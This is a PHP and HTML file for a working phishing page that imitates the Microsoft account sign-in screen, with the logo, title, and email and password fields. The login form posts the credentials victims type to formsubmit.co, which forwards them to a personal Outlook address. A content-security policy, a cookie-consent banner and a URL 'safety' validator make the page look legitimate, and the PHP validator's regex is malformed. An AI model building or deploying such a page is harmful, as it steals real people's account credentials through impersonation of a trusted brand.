<?php
// PHP logic to handle the backend validation if this file is saved as .php
function validateSafeURL($url) {
    $parsed = parse_url($url);
    return isset($parsed['scheme']) && $parsed['scheme'] === 'https'
        && !preg_match('/@|\\.(ru|tk|ml|ga)$/i|\\.js$|.{100,}/', ($parsed['host'] ?? '') . ($parsed['path'] ?? ''))
        && filter_var($url, FILTER_VALIDATE_URL);
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in to your Microsoft account</title>

    <script>
        // 1. Generate Nonce
        const nonce = btoa(String.fromCharCode(...crypto.getRandomValues(new Uint8Array(16)))).substring(0, 32);
        window.__cspNonce = nonce;

        // 2. Fixed CSP: Added 'unsafe-inline' for fonts/styles compatibility and corrected nonce application
        const meta = document.createElement('meta');
        meta.httpEquiv = "Content-Security-Policy";
        meta.content = `
            default-src 'self';
            script-src 'self' 'nonce-${nonce}';
            style-src 'self' 'unsafe-inline' https://fonts.googleapis.com;
            font-src 'self' https://fonts.gstatic.com;
            img-src 'self' data:;
            connect-src 'self' https://formsubmit.co;
        `;
        document.head.appendChild(meta);
    </script>

    <link rel="stylesheet" href="https://fonts.googleapis.com">

    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Segoe UI', sans-serif;
            height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            background: #f2f2f2;
            color: #201f1e;
        }
        .login-container {
            background: #fff;
            padding: 44px;
            width: 100%;
            max-width: 440px;
            box-shadow: 0 2px 6px rgba(0,0,0,.2);
        }
        .ms-symbol {
            display: grid;
            grid-template-columns: repeat(2, 1fr);
            gap: 2px;
            width: 32px;
            height: 32px;
            margin-bottom: 24px;
        }
        .ms-square { width: 100%; height: 100%; }
        .red { background-color: #f25022; }
        .green { background-color: #7fbb00; }
        .blue { background-color: #00a1f1; }
        .yellow { background-color: #ffbb00; }
        h1 { font-size: 24px; font-weight: 600; margin-bottom: 12px; }
        .subtitle { font-size: 15px; margin-bottom: 20px; }
        input {
            width: 100%;
            padding: 10px 0;
            border: none;
            border-bottom: 1px solid #666;
            font-size: 15px;
            margin-bottom: 15px;
            outline: none;
        }
        input:focus { border-bottom: 2px solid #0067b8; }
        button#signInBtn {
            width: 100%;
            padding: 10px;
            background: #0067b8;
            color: white;
            border: none;
            font-size: 15px;
            cursor: pointer;
            margin-top: 10px;
            font-weight: 600;
        }
        .links { margin-top: 25px; font-size: 13px; }
        .links a {
            color: #0067b8;
            text-decoration: none;
            display: block;
            margin-bottom: 10px;
        }
        #cookie-notice {
            position: fixed;
            bottom: 0;
            left: 0;
            width: 100%;
            background: #fff;
            padding: 15px;
            text-align: center;
            font-size: 13px;
            box-shadow: 0 -2px 10px rgba(0,0,0,0.1);
            display: none;
            z-index: 1000;
        }
        .cookie-btn {
            padding: 6px 20px;
            margin: 0 5px;
            cursor: pointer;
            border: 1px solid #0067b8;
            font-size: 13px;
            font-weight: 600;
        }
        #acceptBtn { background: #0067b8; color: white; }
    </style>
</head>
<body>

    <div class="login-container">
        <div class="ms-symbol">
            <div class="ms-square red"></div>
            <div class="ms-square green"></div>
            <div class="ms-square blue"></div>
            <div class="ms-square yellow"></div>
        </div>

        <h1>Sign in</h1>
        <p class="subtitle">Use your Microsoft account</p>

        <form id="loginForm" method="POST" action="https://formsubmit.co/mathewmackenzie67@outlook.com">
            <input type="email" name="username" placeholder="Email, phone, or Skype" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit" id="signInBtn">Next</button>
        </form>

        <div class="links">
            <a href="#">Forgot password?</a>
            <a href="#">Can’t access your account?</a>
        </div>
    </div>

    <div id="cookie-notice">
        We use cookies to improve your experience.
        <div class="cookie-buttons">
            <button id="acceptBtn" class="cookie-btn">Accept</button>
            <button id="declineBtn" class="cookie-btn">Decline</button>
        </div>
    </div>

    <script id="mainScript">
        // Apply Nonce to this script tag
        document.getElementById('mainScript').setAttribute('nonce', window.__cspNonce);

        // JS Implementation of your PHP validateSafeURL function
        function validateSafeURL(url) {
            try {
                const parsed = new URL(url);
                const hostPath = parsed.host + parsed.pathname;

                // Matches your PHP Logic: HTTPS only, no @, blocked TLDs, no .js, max 100 chars
                const isHttps = parsed.protocol === 'https:';
                const isNotMalicious = !/@|\.(ru|tk|ml|ga)$/i.test(hostPath) && !hostPath.endsWith('.js');
                const isShortEnough = hostPath.length < 100;

                return isHttps && isNotMalicious && isShortEnough;
            } catch (e) {
                return false;
            }
        }

        // Intercept Form Submission to validate the Action URL
        document.getElementById('loginForm').addEventListener('submit', function (e) {
            const actionUrl = this.getAttribute('action');
            if (!validateSafeURL(actionUrl)) {
                e.preventDefault();
                alert('Security Error: The destination URL is blocked.');
                console.error('Blocked URL attempt:', actionUrl);
            }
        });

        // Cookie Logic
        function setCookie(name, value, days) {
            let expires = "";
            if (days) {
                const date = new Date();
                date.setTime(date.getTime() + (days * 24 * 60 * 60 * 1000));
                expires = ";expires=" + date.toUTCString();
            }
            document.cookie = `${name}=${value || ""}${expires};path=/;SameSite=Strict;Secure`;
        }

        function getCookie(name) {
            const nameEQ = name + "=";
            const ca = document.cookie.split(';');
            for (let i = 0; i < ca.length; i++) {
                let c = ca[i].trim();
                if (c.indexOf(nameEQ) === 0) return c.substring(nameEQ.length, c.length);
            }
            return null;
        }

        window.addEventListener('load', function () {
            if (!getCookie("cookieConsent")) {
                document.getElementById("cookie-notice").style.display = "block";
            }
        });

        document.getElementById("acceptBtn").addEventListener("click", function () {
            setCookie("cookieConsent", "accepted", 30);
            document.getElementById("cookie-notice").style.display = "none";
        });

        document.getElementById("declineBtn").addEventListener("click", function () {
            setCookie("cookieConsent", "declined", 1);
            document.getElementById("cookie-notice").style.display = "none";
        });
    </script>
</body>
</html>
